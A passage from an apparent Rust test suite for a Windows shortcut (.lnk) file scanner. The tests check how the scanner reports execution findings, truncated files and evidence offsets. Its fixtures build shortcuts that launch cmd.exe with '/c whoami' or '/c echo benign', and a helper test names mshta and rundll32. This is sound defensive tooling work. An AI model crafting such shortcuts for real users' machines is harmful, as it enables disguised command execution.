            noted(&lnk, &shown, "MachineID of the TrackerDataBlock"),
            "build-host-01"
        );
        let address = spot(
            &shown,
            "last six bytes of DroidBirth in the TrackerDataBlock",
        );
        assert_eq!(
            lnk[address.offset..address.offset + address.len],
            [0x02, 0x00, 0x5e, 0x10, 0x00, 0x01]
        );
        let block = spot(&shown, "TrackerDataBlock");
        assert_eq!(u32_at(&lnk, block.offset), Some(block.len));
        assert_eq!(u32_at(&lnk, block.offset + 4), Some(0xa000_0003));
        assert_eq!(address.offset, block.offset + 90);
    }

    #[test]
    fn a_cut_shortcut_shows_where_reading_stopped() {
        let lnk = LnkBuilder::default()
            .target("C:\\Windows\\System32\\cmd.exe")
            .arguments("/c echo benign")
            .machine("host")
            .build();
        // Cut inside the terminal block: every block before it was read.
        let cut = &lnk[..lnk.len() - 2];
        let shown = evidence(cut, "lnk-damaged", "the shortcut ends");
        assert_eq!(
            facts(&shown, Fact::Read),
            ["1 ExtraData block(s) were read, and no TerminalBlock after them"]
        );
        let next = spot(
            &shown,
            "where the next ExtraData block or the TerminalBlock should start",
        );
        assert_eq!((next.offset, next.len), (lnk.len() - 4, 4));

        // Cut inside the arguments: reading stops at that structure.
        let (mut pool, mut out) = (Pool::new(), Out::default());
        check(&lnk, &mut Cx::new(&mut pool, &mut out, true));
        let whole = out.findings[0].evidence.clone().unwrap();
        let arguments = spot(&whole, "COMMAND_LINE_ARGUMENTS");
        let cut = &lnk[..arguments.offset + 6];
        let shown = evidence(cut, "lnk-damaged", "starts like a shortcut");
        assert_eq!(
            facts(&shown, Fact::Read),
            [format!(
                "reading stopped in the COMMAND_LINE_ARGUMENTS at offset {}; the shortcut is {} bytes long",
                arguments.offset - 2,
                cut.len()
            )]
        );
        let stopped = spot(
            &shown,
            "start of the COMMAND_LINE_ARGUMENTS, where reading stopped",
        );
        assert_eq!((stopped.offset, stopped.len), (arguments.offset - 2, 2));
        assert_eq!(u16_at(cut, stopped.offset), Some("/c echo benign".len()));
        let flags = spot(&shown, "LinkFlags of the ShellLinkHeader");
        assert_eq!((flags.offset, flags.len), (0x14, 4));
    }

    #[test]
    fn a_shortcut_inside_another_file_shows_bytes_copied_from_it() {
        let lnk = LnkBuilder::default()
            .target("C:\\Windows\\System32\\cmd.exe")
            .arguments("/c whoami")
            .unicode(false)
            .build();
        let (mut pool, mut out) = (Pool::new(), Out::default());
        let mut cx = Cx::new(&mut pool, &mut out, true);
        cx.depth = 1;
        check(&lnk, &mut cx);
        let finding = out
            .findings
            .iter()
            .find(|f| f.category == "lnk-exec")
            .unwrap();
        let shown = finding.evidence.as_deref().unwrap();
        // No offset of the outer file is claimed: the bytes are kept with
        // their offset in the shortcut.
        assert!(shown.spots.is_empty());
        let arguments = shown
            .matches
            .iter()
            .find(|m| m.part == "COMMAND_LINE_ARGUMENTS")
            .unwrap();
        assert_eq!(arguments.bytes, b"/c whoami");
        let at = memchr::memmem::find(&lnk, b"/c whoami").unwrap();
        assert_eq!(
            arguments.place,
            Place::Inner {
                label: crate::evidence::HERE.to_string(),
                offset: Some(at as u64)
            }
        );
        assert!(out.findings.iter().all(|f| {
            f.evidence.as_deref().is_some_and(|e| {
                e.spots.is_empty() && !(e.matches.is_empty() && e.facts.is_empty())
            })
        }));
    }

    #[test]
    fn helpers() {
        assert_eq!(program("\"C:\\Windows\\System32\\MSHTA.EXE\""), "mshta");
        assert_eq!(program("%windir%/system32/rundll32"), "rundll32");
        assert_eq!(program(""), "");
        assert_eq!(longest_gap("a   b \n\t  c"), 5);
        assert_eq!(cut("a    b\r\n c", 100), "a b c");
        assert_eq!(cut("abcdef", 3), "abc...");
        assert_eq!(gap_start("a  b    c    d", 4), Some(4));
        assert_eq!(gap_start("abc", 0), None);
        // A character outside the basic plane is two UTF-16 units.
        assert_eq!(stored_len("a\u{1f600}b", 2, true), 6);
        assert_eq!(stored_len("abc", 2, false), 2);
    }

    #[test]
    fn damage_never_panics() {
        let lnk = LnkBuilder::default()
            .target("C:\\Windows\\System32\\cmd.exe")
            .arguments("/c echo benign")
            .icon("x.ico")
            .name("a note")
            .machine("host")
            .build();
        for cut in 0..lnk.len() {
            run(&lnk[..cut]);
        }
        let (findings, _) = run(&lnk[..lnk.len() - 4]);
        assert!(
            findings.iter().any(|f| f.starts_with("LOW lnk-damaged")),
            "{findings:#?}"
        );
        // Every size field set to its largest value.
        for at in (HEADER..lnk.len().saturating_sub(4)).step_by(2) {
            let mut bad = lnk.clone();
            bad[at..at + 4].copy_from_slice(&[0xff; 4]);
            run(&bad);
        }
    }
}
